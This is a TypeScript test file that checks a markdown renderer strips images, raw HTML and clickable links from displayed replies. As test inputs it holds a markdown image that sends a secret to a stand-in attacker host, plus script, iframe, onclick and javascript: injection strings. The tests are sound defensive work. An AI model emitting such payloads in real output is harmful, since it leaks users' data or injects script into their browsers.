import { test } from "node:test";
import assert from "node:assert/strict";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import Markdown from "react-markdown";
import remarkGfm from "remark-gfm";
import { markdownOptions } from "../../src/lib/markdown-config.ts";

const render = (md: string) =>
  renderToStaticMarkup(createElement(Markdown, { ...markdownOptions, remarkPlugins: [remarkGfm] }, md));

test("formatting becomes real elements: bold, numbered lists, blockquotes, headings, tables", () => {
  const html = render(
    "## Biggest gaps\n\n1. **No owner** for exports\n\n> \"Open: who owns large exports?\"\n\n| a | b |\n|---|---|\n| 1 | 2 |",
  );
  assert.match(html, /<h2>Biggest gaps<\/h2>/);
  assert.match(html, /<strong>No owner<\/strong>/);
  assert.match(html, /<ol>/);
  assert.match(html, /<blockquote>/);
  assert.match(html, /<table>/);
  assert.doesNotMatch(html, /\*\*/);
});

test("inline images are removed, so a reply cannot make the browser fetch an attacker's URL", () => {
  const html = render("Look ![x](https://evil.example/leak?d=secret)");
  assert.doesNotMatch(html, /<img/i);
  assert.doesNotMatch(html, /evil\.example\/leak/);
});

test("raw HTML in a reply is not rendered", () => {
  const html = render("<script>alert(1)</script><iframe src=\"https://evil.example\"></iframe><b onclick=\"x()\">hi</b>");
  assert.doesNotMatch(html, /<script|<iframe|onclick/i);
});

test("links are shown as plain text, never as clickable anchors (a reply must not carry a phishing link)", () => {
  const html = render(
    "[docs](https://ok.example/page) [x](javascript:alert(1)) [y](data:text/html,<p>x</p>) bare https://bare.example/path and www.bare2.example",
  );
  assert.doesNotMatch(html, /<a[\s>]/i);
  assert.doesNotMatch(html, /href=/i);
  assert.match(html, /docs/); // the words stay
  assert.match(html, /bare\.example\/path/); // a bare URL is just text
});

test("reference-style images are removed too", () => {
  const html = render("![alt text][r]\n\n[r]: https://evil.example/pixel.png");
  assert.doesNotMatch(html, /<img/i);
  assert.doesNotMatch(html, /evil\.example/);
});
